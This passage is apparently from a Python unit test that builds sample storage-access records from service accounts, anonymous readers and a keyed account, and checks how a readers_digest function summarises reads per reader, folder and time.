        at = end - timedelta(minutes=minutes)
        return DataRead(
            at, "raw", reader, kind, answered, key, "203.0.113.9", item, "gcloud", id_ or f"{reader}{minutes}"
        )

    busy = [
        read("job@proj-x.iam.gserviceaccount.com", n, ReaderKind.SERVICE, item=f"runs/r{n % 2}/x")
        for n in range(4)
    ]
    keyed = DataRead(
        end - timedelta(minutes=30),
        "raw",
        "etl@proj-y.iam.gserviceaccount.com",
        ReaderKind.SERVICE,
        True,
        key="k1",
        item="runs/r1/a.txt",
        id="etl",
        home="proj-y",
    )
    nobody = [
        read("", 40, ReaderKind.ANONYMOUS, item="index.html"),
        read("", 41, ReaderKind.ANONYMOUS, answered=False),
    ]
    listing = read("ana@example.com", 50, item="")
    sample = ReadSample(
        reads=(*busy, busy[0]),  # one read twice: counted once
        capped=True,
        strangers=(keyed, *nobody, listing, busy[0]),
        log=ReadLog(True),
    )
    found = readers_digest(sample, end - timedelta(hours=1), end)
    assert [(item.name, item.answered, item.refused) for item in found.readers] == [
        ("", 1, 1),  # read without signing in
        ("etl@proj-y.iam.gserviceaccount.com", 1, 0),  # with a key
        ("job@proj-x.iam.gserviceaccount.com", 4, 0),
        ("ana@example.com", 1, 0),
    ]
    job = found.readers[2]
    assert (job.items, job.stores, job.folders) == (
        2,
        (("raw", 4),),
        (("raw/runs/r0/", 2), ("raw/runs/r1/", 2)),
    )
    assert (job.first, job.last) == (end - timedelta(minutes=3), end)
    assert found.readers[1].keys == ("k1",) and found.readers[3].items == 0  # a listing reads no file
    assert (found.readers[1].home, job.home) == ("proj-y", "")  # where the account belongs, when told
    assert (found.total, found.answered, found.capped) == (8, 7, True)
    assert found.since == end - timedelta(minutes=3)  # the oldest of the newest reads
